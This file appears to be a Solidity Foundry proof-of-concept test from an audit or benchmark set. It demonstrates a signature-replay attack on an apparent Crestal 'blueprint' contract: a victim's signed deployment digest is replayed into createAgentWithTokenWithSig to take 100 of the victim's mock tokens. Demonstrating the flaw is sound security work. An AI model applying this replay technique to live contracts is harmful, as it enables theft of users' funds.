// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_230_L05_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);

        _setupPricing();
        _fundVictim(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // Victim legitimately signs a deployment-request digest.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 before = mockToken.balanceOf(victim);

        // Attacker replays the same signature into createAgentWithTokenWithSig,
        // which shares the identical digest but charges the victim's tokens.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, 100e18, "victim was not charged");
    }

    function _setupPricing() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
